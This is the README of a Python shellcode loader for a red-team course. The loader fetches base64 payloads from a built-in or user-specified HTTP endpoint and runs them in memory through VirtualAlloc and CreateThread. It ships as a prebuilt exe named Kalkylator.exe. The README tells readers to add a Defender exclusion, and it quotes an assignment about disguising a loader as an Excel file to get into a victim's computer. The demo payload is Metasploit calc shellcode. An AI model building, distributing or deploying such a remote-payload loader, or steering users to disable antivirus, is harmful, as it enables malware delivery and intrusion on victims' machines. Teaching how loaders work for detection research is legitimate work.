# NorthDetect Loader

**Windows Execution & Security Detection Research Tool**
Version 0.2.0 · NorthDetect Development

Language: **English** | [Svenska](README.sv.md)

```text
       N
       |
   \   |   /       N  O  R  T  H  D  E  T  E  C  T
    \  |  /
     \ | /         #      ###   ###  ####  ##### ####
   ---\|/---       #     #   # #   # #   # #     #   #
       o           #     #   # ##### #   # ####  ####
   ---/|\---       #     #   # #   # #   # #     #  #
     / | \         #####  ###  #   # ####  ##### #   #
    /  |  \
   /   |   \       Windows loader - isolated lab only
       |
       S           v0.2.0 | (c) 2026 Jennie Söderlund Lärkfors
```

> [!WARNING]
> **Isolated lab environment only.** NorthDetect Loader runs shellcode in its own memory. That is the technique a trojan uses. Run it only on systems you own, or on systems where you have written permission. Deceiving someone into running a payload is unauthorized access to a computer, whatever the intention.
>
> The demo payload is harmless: it only opens Calculator. **The loader runs whatever the endpoint answers and does not check what the bytes do: the endpoint inside the program by default, or whoever answers at the address in `endpoint.txt`.** **`Kalkylator.exe` has never been started when this is written: that it opens Calculator is not verified.** This tool does not try to evade antivirus, and it is not built to.

## Contents

- [Project Overview](#project-overview)
- [How the Loader Demonstration Works](#how-the-loader-demonstration-works)
- [Command-Line Interface](#command-line-interface)
- [Verified Benign Usage Examples](#verified-benign-usage-examples)
- [Testing](#testing)
- [Security Considerations](#security-considerations)
- [Limitations](#limitations)
- [Documentation](#documentation)

## Project Overview

NorthDetect Loader is a loader for education, security research and lab testing with written permission. It is **one Python program, `loader.py`**, with no window of its own. The program has an endpoint and the demo payload inside: it serves the payload on that endpoint, fetches it from there with the library `requests`, or from any endpoint whose address is given, and runs the bytes in its own memory on 64-bit Windows. The demo payload opens Calculator and nothing else.

The loader starts no program of its own. `loader.py` has no `subprocess` and no `startfile`; the text `calc.exe` occurs once, in a comment above the demo payload. Calculator comes from the shellcode.

The owner decided on one loader in Python on 2026-12-16 and on the endpoint inside it on 2026-12-17. The C builder and its window programs were removed from the repository; they remain in the git history (commit `830290c` and earlier). **The project is published**: the source on the branch `main`, and the release `v0.2.0` with the package `northdetect-loader-0.2.0-win64.zip`.

### Components and files

| File | Lines | What it is |
| --- | --- | --- |
| `loader.py` | 257 | The loader, with the endpoint and the demo payload inside. The whole program |
| `identity.py` | 139 | The visual identity in the terminal: the banner, the colours, the lines `[INFO ]`, `[ OK  ]`, `[FAIL ]`, and `VERSION` |
| `build_exe.py` | 73 | Builds `Kalkylator.exe` on Windows with PyInstaller |
| `make_release.py` | 58 | Writes `windows/SHA256SUMS` and the package `dist/northdetect-loader-0.2.0-win64.zip` |
| `windows/Readme.txt` | | English text for the one who downloads the package |
| `windows/Kalkylator.exe` | | The loader, built with PyInstaller on GitHub on 2026-12-17 by the workflow `build-exe.yml`: 13 194 016 bytes. **Never started** |
| `windows/SHA256SUMS` | | The SHA-256 of the two other files, written by `make_release.py` |
| `tests/test_loader.py` | | 22 test functions; 31 tests |
| `tests/test_identity.py` | | 4 tests of the banner and the colours |
| `tests/test_make_release.py` | | 4 tests of the package |
| `tests/test_build_exe.py` | | 3 tests of the build script |
| `pytest.ini` | 4 | `testpaths = tests` |
| `.github/workflows/tests.yml` | | Runs the tests on `ubuntu-latest` and `windows-2025`. Run `50021005106` on 2026-12-17 passed on both: Linux `41 passed, 1 skipped`, Windows `39 passed, 3 skipped` |
| `.github/workflows/build-exe.yml` | | Builds `Kalkylator.exe` on a Windows runner, started by hand. Run `50016209004` built the program of the release |
| `handover/` | | Documents of the paused Toolkit integration. They describe the C builder of 2026-12-08 and are left as they are |

### Why it was built

The project is a school assignment in a cybersecurity programme with a red team course. The assignment, as the owner relayed it (Swedish, verbatim):

> vi ska bygga en loader i utbildningssyfte som vi ska lägga ut på github så läraren kan testa den. ett exempel är då att ett program kan se ut som exempelvis en excelfil, när man klickar på den är det också det, så inget ser konstigt ut, men egentligen är det en loader, så när nån klickat på den kan man komma in och se saker från personens dator. detta är i utbildnignsyfte för redteam kursen vi kommer ha

In English: we shall build a loader for educational purposes and publish it on GitHub so that the teacher can test it. One example is a program that can look like, for example, an Excel file: when you click it, it is also that, so nothing looks strange, but really it is a loader, so when someone has clicked it you can get in and look at things from that person's computer. This is for educational purposes for the red team course we will have.

These are the owner's accounts of the teacher's words, not the teacher's original text. The part about entering a person's computer is **not** implemented: the loader fetches shellcode and runs it, nothing more.

### What it teaches

| Knowledge area | Where it appears in the project |
| --- | --- |
| Loaders and payloads | `run()` takes memory, copies the bytes in, and starts a thread there |
| HTTP with `requests` | One `GET` with timeouts, a status check, JSON and base64 in `fetch()` |
| An HTTP endpoint | `http.server` in a thread of the loader, started by `start_endpoint()` |
| Windows memory management | `VirtualAlloc`, `VirtualProtect`, `VirtualFree`: allocate, change the protection, release |
| Threads | `CreateThread` runs the payload; `WaitForSingleObject` waits for it |
| `ctypes` and the Windows API | `argtypes` and `restype` for every function of `kernel32.dll` |
| Python's `argparse` | The address as an optional argument, `--payload`, `--version`, `--help` |
| Testing | 33 test functions; the tests with bytes that run in memory use six harmless bytes |
| Detection | Defender's reaction to the C programs of the earlier versions |

### The assignment of 2026-12-15 and how the loader meets it

The addition to the assignment, as the owner relayed it (Swedish, verbatim):

> inlämnings uppgift ett är requests lib för att interaktera med en endpunkt tidigare var det en exakt port och ip nu kan den ju göras med arbiträrt så länge du kan få ut json från den. Loadern ska köra shellcode som är en calc inte starta calc.exe för det finns shellcode för det som klr ett program bara för att förtydliga

In English: the first assignment is the `requests` library for interacting with an endpoint. Earlier the endpoint was an exact port and IP; now it can be any endpoint, as long as JSON can be got from it. The loader shall run shellcode that is a calc, not start `calc.exe`.

| Requirement | How the loader meets it | Status |
| --- | --- | --- |
| The `requests` library | `fetch()` makes one `requests.get(address, timeout=(5, 10))` at `loader.py:147` | Observed on Linux |
| Any address, as long as JSON comes from it | The address is the argument, or the first line of `endpoint.txt` next to the program when that file exists; without both, the endpoint inside the program. The answer must be JSON with the field `payload` in base64 | Observed on Linux |
| Shellcode that is a calculator, not a program the loader starts | `run()` runs the bytes in memory: `VirtualAlloc` at `loader.py:201`, `CreateThread` at `loader.py:209`. `loader.py` has no `subprocess`, no `startfile`, and `calc.exe` only in a comment | `run()` is verified on Windows with six harmless bytes, not with the demo payload. **Calculator is not verified: `Kalkylator.exe` has never been started** |
| The teacher only clicks | `Kalkylator.exe`: one program with the endpoint and the demo payload inside, built with PyInstaller | Built and published in the release `v0.2.0`. **It has never been started**, so Calculator is not verified |

## How the Loader Demonstration Works

**Shellcode** is raw machine code. It has no file header and no start address, so Windows cannot start it as a program. **A loader** makes Windows run it anyway: it takes memory in its own process, copies the shellcode there, marks the memory as executable and starts a thread at that address. **The payload** is the shellcode that does the actual work. In this project the demo payload starts Calculator.

```mermaid
sequenceDiagram
    actor T as The user
    participant L as Loader (Kalkylator.exe)
    participant E as The endpoint inside the loader
    participant M as Memory of the loader
    participant S as Shellcode
    participant C as Calculator
    T->>L: Double-click
    L->>E: Serve the payload on the loopback address, port 8000
    L->>E: GET /payload over HTTP (requests)
    E-->>L: Log the request, answer 200 with JSON
    L->>M: VirtualAlloc, copy the bytes, VirtualProtect
    L->>S: CreateThread at the start of the memory
    S->>C: Start Calculator
    S-->>L: The thread ends
    L->>M: VirtualFree
    L-->>T: [ OK  ] The payload thread has ended with code n
```

### What happens when the program starts

1. `main()` reads the command line: one optional argument, the address; `--payload <file>`; `--version`; `--help`.
2. The banner is printed at every start (`loader.py:235`), except for `--version`. `--help` shows the banner as the first part of the help menu.
3. `endpoint_payload()`: the demo payload, or the content of the file of `--payload`.
4. `start_endpoint()` starts **the endpoint inside the program** in a background thread on `127.0.0.1`, port `8000` (`ENDPOINT`, `loader.py:48`), and writes `[ OK  ] Endpoint http://127.0.0.1:8000/payload serves <N> bytes`. Is the address already taken by another program, the endpoint does not start, nothing is written about it, and the loader goes on (observed in a test).
5. `endpoint_address()`: the address is the argument. Without an argument it is the first line of `endpoint.txt` next to the program, **if that file exists**. Without both it is the endpoint inside the program. `endpoint_file()` finds the file next to `loader.py`, and next to the exe file when the loader is built. The file is read as UTF-8, with or without the mark of Notepad at the start. An `endpoint.txt` that exists and is empty is an error.
6. `[INFO ] GET <address>`, then `fetch()`: **one** `requests.get` with five seconds for the connection and ten for the answer (`loader.py:147`). The request goes over HTTP to the endpoint, also when that is the one inside the program.
7. The endpoint logs the request **before** it answers (`loader.py:89`): `[INFO ] 127.0.0.1 GET /payload 200 python-requests/<version>`.
8. The answer must have status 200. `answer.json()` reads the JSON. The field `payload` must be text; `base64.b64decode(field, validate=True)` gives the bytes, which must not be empty.
9. `[ OK  ] Payload from the endpoint: <N> bytes`.
10. `run()` runs the bytes in the loader's own memory, through `ctypes` and `kernel32.dll`: `VirtualAlloc` (reserve and commit, readable and writable), `ctypes.memmove` (copy the bytes), `VirtualProtect` (readable and executable), `CreateThread` at the start of the memory, `WaitForSingleObject` without a time limit, `GetExitCodeThread`, then `VirtualFree` in a `finally` and `CloseHandle`. The function returns the exit code of the thread. `argtypes` and `restype` are set for every function.
11. `[ OK  ] The payload thread has ended with code <n>`; the program ends with code 0, and the endpoint inside it ends with the program.

Every failure gives one line `[FAIL ] <reason>` on the error output and exit code 1. The program is never silent.

### What is sent and received

The request, as the endpoint received it on 2026-12-16:

```text
Host: 127.0.0.1:45965
User-Agent: python-requests/2.34.2
Accept-Encoding: gzip, deflate, br, zstd
Accept: */*
Connection: keep-alive
```

One `GET`. No body, no cookie, no name, nothing of the computer. The answer of the endpoint, status 200 with `Content-Type: application/json; charset=utf-8`:

```text
{"payload": "<the 296 bytes of the demo payload in base64>"}
```

## Command-Line Interface

The loader takes one optional argument, the address. The help menu, `python3 loader.py --help`, observed on 2026-12-17 at 80 characters:

```text
usage: loader.py [-h] [--payload PAYLOAD] [--version] [address]

       N
       |
   \   |   /       N  O  R  T  H  D  E  T  E  C  T
    \  |  /
     \ | /         #      ###   ###  ####  ##### ####
   ---\|/---       #     #   # #   # #   # #     #   #
       o           #     #   # ##### #   # ####  ####
   ---/|\---       #     #   # #   # #   # #     #  #
     / | \         #####  ###  #   # ####  ##### #   #
    /  |  \
   /   |   \       Windows loader - isolated lab only
       |
       S           v0.2.0 | (c) 2026 Jennie Söderlund Lärkfors

NorthDetect Loader is a loader for education, security research and lab
testing with written permission. It serves the demo payload on an endpoint
inside the program, fetches it from there with the library requests, or from
any endpoint whose address is given, and runs the bytes in its own memory on
64-bit Windows. The demo payload opens Calculator and nothing else.

positional arguments:
  address            any http:// or https:// address that answers with JSON;
                     without it, the first line of endpoint.txt next to the
                     program, else the endpoint inside the program

options:
  -h, --help         show this help message and exit
  --payload PAYLOAD  raw shellcode in a .bin file that the endpoint inside the
                     program serves, for an isolated lab only. Without it the
                     demo payload is served
  --version          show program's version number and exit

examples:
  python loader.py  # the endpoint inside the program, else endpoint.txt
  python loader.py http://10.0.0.5:8000/payload  # any endpoint with JSON
```

In a terminal the rose is dark green, LOADER and the version turquoise, NORTHDETECT white and the tagline grey-blue. Colours were not seen on Windows. `python3 loader.py --version` prints `loader.py 0.2.0`.

`python3 loader.py`, with no argument and no `endpoint.txt` beside it, run twice in a row on Linux. Both runs, observed on 2026-12-17 (the banner comes first):

```text
[ OK  ] Endpoint http://127.0.0.1:8000/payload serves 296 bytes
[INFO ] GET http://127.0.0.1:8000/payload
[INFO ] 127.0.0.1 GET /payload 200 python-requests/2.34.2
[ OK  ] Payload from the endpoint: 296 bytes
[FAIL ] The loader runs on 64-bit Windows only.
```

Exit code 1. On Windows the last line is expected to be the one below, and Calculator open: not observed. The exit code of the thread is whatever the shellcode leaves; `0` is not promised.

```text
[ OK  ] The payload thread has ended with code <n>
```

`python3 loader.py http://127.0.0.1:9/payload` (nothing listens there), observed on Linux:

```text
[ OK  ] Endpoint http://127.0.0.1:8000/payload serves 296 bytes
[INFO ] GET http://127.0.0.1:9/payload
[FAIL ] No endpoint answers at http://127.0.0.1:9/payload
```

The failure lines:

| Situation | Lines | Exit code |
| --- | --- | --- |
| Address without `http://` or `https://` | The line of the endpoint, then `[INFO ] GET <address>`, then `[FAIL ] Not a valid http:// or https:// address: <address>` | 1 |
| Nothing listens at the address given | The line of the endpoint, `[INFO ] GET <address>`, then `[FAIL ] No endpoint answers at <address>` | 1 |
| Other path on an endpoint | `[FAIL ] The endpoint answers with status 404, not 200` (any other status than 200 is named) | 1 |
| Answer that is not JSON | `[FAIL ] The answer is not JSON` | 1 |
| JSON without the field `payload` as text | `[FAIL ] The JSON has no field "payload" with text` | 1 |
| Field is not base64 | `[FAIL ] The field "payload" is not base64` | 1 |
| Field is empty | `[FAIL ] The field "payload" is empty` | 1 |
| `endpoint.txt` exists but is empty | `[FAIL ] endpoint.txt is empty: write the address on one line` | 1 |
| Certificate that the computer does not trust | `[FAIL ] The certificate of <address> is not trusted by this computer` | 1 |
| Other error from `requests` | `[FAIL ] requests could not get <address>: <the text of requests>` | 1 |
| `--payload` names a file that cannot be read | `[FAIL ] The payload file can not be read: <path>` | 1 |

Without an argument and without `endpoint.txt` nothing fails: that is the normal case, and the endpoint inside the program is asked.

## Verified Benign Usage Examples

### 1. For the teacher: download and test

**`Kalkylator.exe` has never been started when this is written.** The steps below show what it is built to do; the lines and Calculator are expected, not observed.

1. On the page of the repository, click the green button **Code** and then **Download ZIP**. The ZIP holds one folder, `northdetect-loader-main`.
2. **Before you unpack it**, add an exclusion for the folder in Microsoft Defender, in PowerShell as administrator. The demo payload is the same as in the C programs, which Defender detected; whether Defender reacts to the Python loader is not tested.

   ```powershell
   Add-MpPreference -ExclusionPath C:\labb
   ```

3. Unpack the ZIP and open the folder `windows` in it.
4. **Double-click `Kalkylator.exe`.** One program, one window. After the banner the window shows, in this order: the endpoint's line, the request, the endpoint's line for the request, the payload, and then Calculator opens. That is the shellcode, fetched from the endpoint inside the program and run in the loader's memory. **Expected, not observed:** the lines are under [Command-Line Interface](#command-line-interface); the owner tests the download from GitHub next.
5. Close the window. **Remove the Defender exclusion** when you are done, in PowerShell as administrator:

   ```powershell
   Remove-MpPreference -ExclusionPath C:\labb
   ```

**Another endpoint.** No `endpoint.txt` is shipped. The file is optional: to ask another endpoint, create `endpoint.txt` next to the program and write the address on the first line. No new build is needed. An endpoint on another machine and `https` are not tested.

**The second way: the release page.** The release `v0.2.0` holds the same three files as the package `northdetect-loader-0.2.0-win64.zip`: 12 977 253 bytes, SHA-256 `63b2dea5f2c06c744956a9545866010626a2b67aa7a90399909ef9236f538542`. On Linux:

```bash
wget https://github.com/jennie-cyber/northdetect-loader/releases/download/v0.2.0/northdetect-loader-0.2.0-win64.zip
sha256sum northdetect-loader-0.2.0-win64.zip
```

The value must be the one on the release page, the one above. Unpack the package and check the files: `sha256sum -c SHA256SUMS` gives `Kalkylator.exe: OK` and `Readme.txt: OK` (checked on the Work-VM).

### 2. Run from the source

By its code the project needs Python 3.10 or later (`Path.write_text(newline=...)` in `make_release.py`); it is verified with 3.14.10 only. 64-bit, with `requests`: `sudo apt install python3-requests` on Linux, `py -m pip install requests` on Windows. The memory steps run on 64-bit Windows only; on Linux the run ends after the payload is fetched.

Download the repository as a ZIP on Linux:

```bash
wget https://github.com/jennie-cyber/northdetect-loader/archive/refs/heads/main.zip
```

In the folder of the project, one command is enough: the program serves the demo payload on its own endpoint and fetches it from there. With an argument it asks that endpoint instead. `--payload <file>` makes the endpoint inside the program serve raw shellcode from a `.bin` file, for the isolated lab only.

```bash
python loader.py
python loader.py http://10.0.0.5:8000/payload
python loader.py --payload egen.bin
```

A file that cannot be read gives `[FAIL ] The payload file can not be read: <path>`.

### 3. Build the program and the package

Two ways, with the same `build_exe.py`.

**On GitHub, by hand.** The workflow `build-exe.yml` builds the program on a Windows runner; the exe file comes back as the artifact `kalkylator` of the run (`gh run download <run> -n kalkylator`). This is how the program of the release was built: run `50016209004`, on 2026-12-17, with PyInstaller 6.22.3. The build took eleven seconds; the program was not started on the runner.

**On one's own 64-bit Windows machine**, with PyInstaller and requests installed:

```bash
python -m pip install pyinstaller requests
python build_exe.py
```

`build_exe.py` runs `python -m PyInstaller --onefile --clean --noconfirm --name Kalkylator loader.py`; the program ends up in `dist/Kalkylator.exe`, intermediate files in `dist/build`. Copy `dist/Kalkylator.exe` into `windows/`; `python3 make_release.py` writes `windows/SHA256SUMS` and the package `dist/northdetect-loader-0.2.0-win64.zip` with `Kalkylator.exe`, `Readme.txt` and `SHA256SUMS`. Without the program it ends with `[FAIL ] Missing in windows: Kalkylator.exe. Build the program on 64-bit Windows first: python build_exe.py`.

PyInstaller gives another hash each time: the same source gives the same program with another hash. Not measured here; the program was built once.

## Testing

Run from the project folder:

```bash
python3 -m pytest -q
```

| What | Status on 2026-12-17 |
| --- | --- |
| The test suite on Linux (Kali Work-VM, Python 3.14.10, requests 2.34.2, pytest 9.1.1) | Observed: `41 passed, 1 skipped in 8.86 s` (42 tests) |
| The jobs on GitHub, run `50021005106` on commit `e3c78b813e`, 2026-12-17 | Observed: Linux (`ubuntu-latest`) `41 passed, 1 skipped in 8.53s`; Windows (`windows-2025`) `39 passed, 3 skipped in 12.06s`. The four tests with six harmless bytes passed on both |
| The loader fetches the demo payload from the endpoint of `loader.py`, and the endpoint logs `python-requests/` | Observed in the tests |
| `main()` with nothing serves and fetches on its own and prints the five lines in their order; with `--payload` it serves that file; with an address it asks that one and not the endpoint inside | Observed in the tests |
| The address falls back to the endpoint inside the program when there is no `endpoint.txt` | Observed in the tests |
| Eight answers without a payload and three addresses without `http://` or `https://` are refused with their own line | Observed in the tests |
| `start_endpoint()` serves a payload on a free port and gives up when the address is taken | Observed in the tests |
| The demo payload in `loader.py` is 296 bytes with the SHA-256 below; the endpoint answers JSON, 404 elsewhere, and logs every request | Observed in the tests |
| The banner, the colours and the help menu | Observed on Linux; the colours not seen on Windows |
| `run()` on Windows: the five memory steps through `ctypes` | **Verified on the GitHub runner, with six harmless bytes** (`mov eax, 42; ret`): `test_run_executes_bytes_in_memory_on_windows` gave the thread's exit code 42. Verified from the source, not with the demo payload |
| That the loader opens Calculator | **Not verified.** The demo payload has never run through the Python loader anywhere; it ran on Windows only from the C programs, on 2026-12-15 |
| `Kalkylator.exe` | Built on GitHub on 2026-12-17: 13 194 016 bytes, SHA-256 `9ed9db79a5ce0403960c10134b477a28a12337beb3c477ab3d30d3f4c6f97652`. A console program, not signed. **Never started** |
| The package `northdetect-loader-0.2.0-win64.zip` | 12 977 253 bytes, SHA-256 `63b2dea5f2c06c744956a9545866010626a2b67aa7a90399909ef9236f538542`. Unpacked and checked: `Kalkylator.exe: OK`, `Readme.txt: OK` |
| The ZIP under **Code → Download ZIP** and the package of the release, downloaded without an account on 2026-12-17 | Observed: the ZIP holds `windows/` with the three files, `sha256sum -c SHA256SUMS` gives 2 times `OK`; the package gives its SHA-256 |
| Defender's reaction to the Python loader, `Kalkylator.exe` and the package | **Not tested** |
| `https`, an endpoint on another machine, a proxy | Not tested |
| Windows 10 or 11 on a real machine | Not tested |

## Security Considerations

**The loader runs whatever the endpoint answers.** It does not check what the bytes do, and it has no fallback: without an answer it writes one line with the reason and ends. By default the endpoint is inside the program, on the loopback address `127.0.0.1`, port `8000`, and it lives as long as the program. To ask another endpoint, create `endpoint.txt` next to the program: whoever can write in that folder, or who answers at the address, decides what runs in the loader's memory. When another program already listens on `127.0.0.1:8000`, the loader does not start its own endpoint and asks the address it has: whatever answers there decides (by the code; the refusal is observed in a test, the fetch from another program there is not tested). Point it only at an endpoint you control, and in the isolated lab only.

**The demo payload is harmless.** It is 296 bytes with SHA-256 `8aa47dcf594680ceb9f7e68d8468065109f4b75388d884949a1568675a9b72b2`: Metasploit `windows/x64/exec` with `CMD=C:\Windows\System32\calc.exe`, with bytes 229 to 232 changed to `E0 1D 2A 0A` so that the payload ends only its own thread. It opens Calculator and does nothing else. It is stored as 592 hex characters at `loader.py:55`, so the file holds text, not the raw bytes.

**The technique is not harmless.** With another endpoint the same loader could run anything. Treat every loader as dangerous, whatever its author says about it.

**The request carries little.** One `GET`, no body, no cookie, nothing of the computer. `requests` reads the proxy settings of the environment (`HTTP_PROXY`, `HTTPS_PROXY`, `NO_PROXY`); nothing was tested with a proxy.

**Antivirus.** This tool does not try to get past antivirus, and it is not built to. The only Defender observation of the project is from the C programs: `Trojan:Win64/Meterpreter.E` on `loader.exe` and the release of 0.1.0, observed on 2026-12-06. That says nothing about the Python loader, whose reaction is not tested.

## Limitations

- `run()` is verified on Windows with six harmless bytes, from the source. It has never run the demo payload.
- `Kalkylator.exe` is built and published in the release `v0.2.0`, but it has never been started. That it opens Calculator is not verified.
- Defender is not tested on the Python loader, on `Kalkylator.exe` or on the package.
- No fallback: without an answer the loader ends with one line.
- The loader runs on 64-bit Windows only.
- The colours of the banner were not seen on Windows.
- `https`, an endpoint on another machine and a proxy are not tested.
- The loader has no window of its own. The decoy of the assignment's example, a program that looks like something else, is not part of this version.
- The teacher's words are known only as the owner relayed them.
- No licence has been chosen for the repository. Until one is, all rights are reserved.
- Windows 10 or 11 on a real machine is not tested. The exe file is not signed and is expected to need Windows 10 or later, because Python 3.14 needs it.

## Documentation

| Document | Contents |
| --- | --- |
| [docs/architecture.md](docs/architecture.md) | How the loader works |
| [docs/code-walkthrough.md](docs/code-walkthrough.md) | Walk through the code |
| [docs/user-guide.md](docs/user-guide.md) | How to test safely, step by step |
| [docs/test-matrix.md](docs/test-matrix.md) | Every check with its result |
| [docs/test-results.md](docs/test-results.md) | Environment, commands and results |
| [docs/assignment-requirements.md](docs/assignment-requirements.md) | The requirements with their status |
| [docs/detection-analysis.md](docs/detection-analysis.md) | Defender: what is observed and what is not |
| [docs/release-notes.md](docs/release-notes.md) | Release notes |
| [CHANGELOG.md](CHANGELOG.md) | Version history |
| [SECURITY.md](SECURITY.md) | Security policy |
